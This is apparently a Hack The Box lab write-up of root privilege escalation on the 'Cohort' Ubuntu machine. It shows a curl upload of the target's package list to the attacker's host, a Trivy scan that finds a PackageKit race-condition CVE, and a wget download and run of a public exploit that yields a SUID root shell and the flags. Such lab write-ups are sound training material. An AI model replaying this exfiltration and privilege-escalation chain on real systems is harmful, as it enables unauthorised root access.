![](/assets/img/hack-the-box-machine-season-11-cohort-easy-linux/hack-the-box-machine-season-11-cohort-easy-linux-7cd305981d15f2550e82ad70dac7d6cb.png)

```bash
marimo@cohort:~$ ls
notebooks  user.txt
marimo@cohort:~$ cat user.txt
xxxxxx20c1ee674895ffadcedc562479
marimo@cohort:~$
```

After checking many things to perform privilege escalation, i found this when checking for dpkg packages version to identified CVE if exist. Firstly, i check for the machine OS version.

![](/assets/img/hack-the-box-machine-season-11-cohort-easy-linux/hack-the-box-machine-season-11-cohort-easy-linux-85098d10bb05e2bcc672c795bb96ce75.png)

```bash
marimo@cohort:~$ ls
notebooks  user.txt
marimo@cohort:~$ cat user.txt
94068620c1ee674895ffadcedc562479
marimo@cohort:~$ uname -a
Linux cohort 6.8.0-136-generic #136-Ubuntu SMP PREEMPT_DYNAMIC Wed Jul  1 21:53:05 UTC 2026 x86_64 x86_64 x86_64 GNU/Linux
marimo@cohort:~$ uname -m
x86_64
marimo@cohort:~$ cat /etc/os-release
PRETTY_NAME="Ubuntu 24.04.4 LTS"
NAME="Ubuntu"
VERSION_ID="24.04"
VERSION="24.04.4 LTS (Noble Numbat)"
VERSION_CODENAME=noble
ID=ubuntu
ID_LIKE=debian
HOME_URL="https://www.ubuntu.com/"
SUPPORT_URL="https://help.ubuntu.com/"
BUG_REPORT_URL="https://bugs.launchpad.net/ubuntu/"
PRIVACY_POLICY_URL="https://www.ubuntu.com/legal/terms-and-policies/privacy-policy"
UBUNTU_CODENAME=noble
LOGO=ubuntu-logo
marimo@cohort:~$
```

Download Trivy and create folder

![](/assets/img/hack-the-box-machine-season-11-cohort-easy-linux/hack-the-box-machine-season-11-cohort-easy-linux-b27421ac4bceb53af1755efcaad6bcd0.png)

```bash
┌──(nhannha㉿conmeo)-[~/htbMachine/season-11/Cohort]
└─$ sudo apt install trivy -y
[sudo] password for nhannha:
The following package was automatically installed and is no longer required:
  libplacebo351
Use 'sudo apt autoremove' to remove it.

Installing:
  trivy

Summary:
  Upgrading: 0, Installing: 1, Removing: 0, Not Upgrading: 2997
  Download size: 47.1 MB
  Space needed: 241 MB / 3,732 MB available

Get:1 http://kali.download/kali kali-rolling/main amd64 trivy amd64 0.66.0-0kali1 [47.1 MB]
Fetched 47.1 MB in 28s (1,698 kB/s)
Selecting previously unselected package trivy.
(Reading database ... 604254 files and directories currently installed.)
Preparing to unpack .../trivy_0.66.0-0kali1_amd64.deb ...
Unpacking trivy (0.66.0-0kali1) ...
Setting up trivy (0.66.0-0kali1) ...
Processing triggers for kali-menu (2025.3.0) ...

┌──(nhannha㉿conmeo)-[~/htbMachine/season-11/Cohort]
└─$ mkdir -p rootfs/var/lib/dpkg rootfs/etc

┌──(nhannha㉿conmeo)-[~/htbMachine/season-11/Cohort]
└─$
```

Get dpkg status file and os-release
Result at attacker machine

![](/assets/img/hack-the-box-machine-season-11-cohort-easy-linux/hack-the-box-machine-season-11-cohort-easy-linux-7c9e17160237ff1df0a77fb6a0e70141.png)

```bash
┌──(nhannha㉿conmeo)-[~/htbMachine/season-11/Cohort]
└─$ cd rootfs/var/lib/dpkg

┌──(nhannha㉿conmeo)-[~/…/rootfs/var/lib/dpkg]
└─$ python3 -m uploadserver 8881
File upload available at /upload
Serving HTTP on 0.0.0.0 port 8881 (http://0.0.0.0:8881/) ...
10.129.20.161 - - [08/Aug/2026 23:27:48] [Uploaded] "status" --> /home/kali/htbMachine/season-11/Cohort/rootfs/var/lib/dpkg/status
10.129.20.161 - - [08/Aug/2026 23:27:48] "POST /upload HTTP/1.1" 204 -
^C
Keyboard interrupt received, exiting.

┌──(nhannha㉿conmeo)-[~/…/rootfs/var/lib/dpkg]
└─$ ls
status

┌──(nhannha㉿conmeo)-[~/…/rootfs/var/lib/dpkg]
└─$ cd ../..

┌──(nhannha㉿conmeo)-[~/…/season-11/Cohort/rootfs/var]
└─$ ls
lib

┌──(nhannha㉿conmeo)-[~/…/season-11/Cohort/rootfs/var]
└─$ cd ,,
cd: no such file or directory: ,,

┌──(nhannha㉿conmeo)-[~/…/season-11/Cohort/rootfs/var]
└─$ cd ..

┌──(nhannha㉿conmeo)-[~/htbMachine/season-11/Cohort/rootfs]
└─$ ls
etc  var

┌──(nhannha㉿conmeo)-[~/htbMachine/season-11/Cohort/rootfs]
└─$ cd etc

┌──(nhannha㉿conmeo)-[~/…/season-11/Cohort/rootfs/etc]
└─$ ls

┌──(nhannha㉿conmeo)-[~/…/season-11/Cohort/rootfs/etc]
└─$ python3 -m uploadserver 8881
File upload available at /upload
Serving HTTP on 0.0.0.0 port 8881 (http://0.0.0.0:8881/) ...
10.129.20.161 - - [08/Aug/2026 23:29:05] [Uploaded] "os-release" --> /home/kali/htbMachine/season-11/Cohort/rootfs/etc/os-release
10.129.20.161 - - [08/Aug/2026 23:29:05] "POST /upload HTTP/1.1" 204 -
^C
Keyboard interrupt received, exiting.

┌──(nhannha㉿conmeo)-[~/…/season-11/Cohort/rootfs/etc]
└─$ cd ..

┌──(nhannha㉿conmeo)-[~/htbMachine/season-11/Cohort/rootfs]
└─$ tree
.
├── etc
│   └── os-release
└── var
    └── lib
        └── dpkg
            └── status

5 directories, 2 files

┌──(nhannha㉿conmeo)-[~/htbMachine/season-11/Cohort/rootfs]
└─$
```

Victim result

![](/assets/img/hack-the-box-machine-season-11-cohort-easy-linux/hack-the-box-machine-season-11-cohort-easy-linux-6a20df26bc59fe3ac896309b8518e900.png)

```bash
marimo@cohort:~$ ls -la /var/lib/dpkg/status
-rw-r--r-- 1 root root 667567 Jul 28 11:24 /var/lib/dpkg/status
marimo@cohort:~$ head -n 10 /var/lib/dpkg/status
Package: adduser
Status: install ok installed
Priority: important
Section: admin
Installed-Size: 452
Maintainer: Ubuntu Developers <ubuntu-devel-discuss@lists.ubuntu.com>
Architecture: all
Multi-Arch: foreign
Version: 3.137ubuntu1
Depends: passwd
marimo@cohort:~$ curl "http://10.10.17.79:8881/upload" -F 'files=@/var/lib/dpkg/status'
marimo@cohort:~$ curl "http://10.10.17.79:8881/upload" -F 'files=@/etc/os-release'
marimo@cohort:~$
```

Adding available to fix error.

![](/assets/img/hack-the-box-machine-season-11-cohort-easy-linux/hack-the-box-machine-season-11-cohort-easy-linux-3bdbfe3f65af524cc71801344a482d87.png)

```bash
┌──(nhannha㉿conmeo)-[~/htbMachine/season-11/Cohort]
└─$ touch rootfs/var/lib/dpkg/available
```

The result return an interesting CVE

![](/assets/img/hack-the-box-machine-season-11-cohort-easy-linux/hack-the-box-machine-season-11-cohort-easy-linux-87204aca3620f11fdea4a9562f1dd0f0.png)

```bash
│                                       ├────────────────┤          │          │                   ├──────────────────┼──────────────────────────────────────────────────────────────┤
│                                       │ CVE-2026-64531 │          │          │                   │                  │ kernel: net: openvswitch: reject oversized nested action     │
│                                       │                │          │          │                   │                  │ attrs                                                        │
│                                       │                │          │          │                   │                  │ https://avd.aquasec.com/nvd/cve-2026-64531                   │
├───────────────────────────────────────┼────────────────┤          ├──────────┼───────────────────┼──────────────────┼──────────────────────────────────────────────────────────────┤
│ packagekit                            │ CVE-2026-41651 │          │ fixed    │ 1.2.8-2ubuntu1.2  │ 1.2.8-2ubuntu1.5 │ PackageKit: race condition vulnerability leads to arbitrary  │
│                                       │                │          │          │                   │                  │ package installation as root                                 │
│                                       │                │          │          │                   │                  │ https://avd.aquasec.com/nvd/cve-2026-41651                   │
├───────────────────────────────────────┤                │          │          │                   │                  │                                                              │
│ packagekit-tools                      │                │          │          │                   │                  │                                                              │
│                                       │                │          │          │                   │                  │                                                              │
│                                       │                │          │          │                   │                  │                                                              │
└───────────────────────────────────────┴────────────────┴──────────┴──────────┴───────────────────┴──────────────────┴──────────────────────────────────────────────────────────────┘

┌──(nhannha㉿conmeo)-[~/htbMachine/season-11/Cohort]
└─$ trivy rootfs rootfs/ --distro ubuntu/24.04 --severity HIGH,CRITICAL
```

I found the exploit on github

![](/assets/img/hack-the-box-machine-season-11-cohort-easy-linux/hack-the-box-machine-season-11-cohort-easy-linux-2fe72d65e1dc297692c66b594c4f5fd6.png)

Download it and upload it to the target machine
Attacker result

![](/assets/img/hack-the-box-machine-season-11-cohort-easy-linux/hack-the-box-machine-season-11-cohort-easy-linux-d767fb90a17c55db2a555047f7e31c84.png)

```bash
┌──(nhannha㉿conmeo)-[~/htbMachine/season-11/Cohort]
└─$ ls
CVE-2026-41651  lse.sh  port.txt  rootfs  test.py

┌──(nhannha㉿conmeo)-[~/htbMachine/season-11/Cohort]
└─$ cd CVE-2026-41651

┌──(nhannha㉿conmeo)-[~/htbMachine/season-11/Cohort/CVE-2026-41651]
└─$ ls
cve-2026-41651  Dockerfile  Makefile  README.md  src

┌──(nhannha㉿conmeo)-[~/htbMachine/season-11/Cohort/CVE-2026-41651]
└─$ file cve-2026-41651
cve-2026-41651: ELF 64-bit LSB pie executable, x86-64, version 1 (SYSV), dynamically linked, interpreter /lib64/ld-linux-x86-64.so.2, BuildID[sha1]=1e5e46702d83bd4418094c853c45a240e4e64326, for GNU/Linux 4.4.0, not stripped

┌──(nhannha㉿conmeo)-[~/htbMachine/season-11/Cohort/CVE-2026-41651]
└─$ python3 -m http.server 8881
Serving HTTP on 0.0.0.0 port 8881 (http://0.0.0.0:8881/) ...
10.129.20.161 - - [09/Aug/2026 00:04:16] "GET /cve-2026-41651 HTTP/1.1" 200 -

```

Target result

![](/assets/img/hack-the-box-machine-season-11-cohort-easy-linux/hack-the-box-machine-season-11-cohort-easy-linux-cc379e6703109712df7909baf6c0c634.png)

```bash
marimo@cohort:~$ wget http://10.10.17.79:8881/cve-2026-41651
--2026-08-09 04:03:48--  http://10.10.17.79:8881/cve-2026-41651
Connecting to 10.10.17.79:8881... connected.
HTTP request sent, awaiting response... 200 OK
Length: 27544 (27K) [application/octet-stream]
Saving to: ‘cve-2026-41651’

cve-2026-41651            100%[=====================================>]  26.90K  71.4KB/s    in 0.4s

2026-08-09 04:03:50 (71.4 KB/s) - ‘cve-2026-41651’ saved [27544/27544]

marimo@cohort:~$ dpkg check libglib2.0-dev
dpkg: error: need an action option

Type dpkg --help for help about installing and deinstalling packages [*];
Use 'apt' or 'aptitude' for user-friendly package management;
Type dpkg -Dhelp for a list of dpkg debug flag values;
Type dpkg --force-help for a list of forcing options;
Type dpkg-deb --help for help about manipulating *.deb files;

Options marked [*] produce a lot of output - pipe it through 'less' or 'more' !
marimo@cohort:~$ dpkg -l libglib2.0-dev
Desired=Unknown/Install/Remove/Purge/Hold
| Status=Not/Inst/Conf-files/Unpacked/halF-conf/Half-inst/trig-aWait/Trig-pend
|/ Err?=(none)/Reinst-required (Status,Err: uppercase=bad)
||/ Name           Version      Architecture Description
+++-==============-============-============-=================================
un  libglib2.0-dev <none>       <none>       (no description available)
marimo@cohort:~$
```

Start the exploit and get the flag

![](/assets/img/hack-the-box-machine-season-11-cohort-easy-linux/hack-the-box-machine-season-11-cohort-easy-linux-45095415c898b4a9ba76803ca681f450.png)

```bash
marimo@cohort:~$ chmod +x cve-2026-41651
marimo@cohort:~$ ./cve-2026-41651
═══════════════════════════════════════════════════
 CVE-2026-41651 — PackageKit TOCTOU LPE
═══════════════════════════════════════════════════
[*] Building packages (pure C)...
[+] dummy   : /tmp/.pk-dummy-2049.deb
[+] payload : /tmp/.pk-payload-2049.deb
[*] Transaction : /2_bcdaeccd
[*] Step 1 : InstallFiles(SIMULATE=0x4, dummy) [async]
[*] Step 2 : InstallFiles(NONE=0x0, payload) [async]
[*] Waiting for dispatch (30 s max)...
[!] PK error 48: Failed to obtain authentication.
[*] Finished (exit=2, 0 ms)
[*] Loop ran for 36 ms
[*] Polling for payload (120 s max)...
[*] t+1s: payload=exists dpkg_lock=free suid=not yet
[*] t+2s: payload=exists dpkg_lock=free suid=not yet

[+] SUCCESS — SUID bash at t+1200ms
uid=1000(marimo) gid=1000(marimo) euid=0(root) groups=1000(marimo)
.suid_bash: cannot set terminal process group (-1): Inappropriate ioctl for device
.suid_bash: no job control in this shell
.suid_bash-5.2# id
uid=1000(marimo) gid=1000(marimo) euid=0(root) groups=1000(marimo)
.suid_bash-5.2# cat /root/root.txt
xxxx32fceb744a11c675b7f884f8af
.suid_bash-5.2#
```
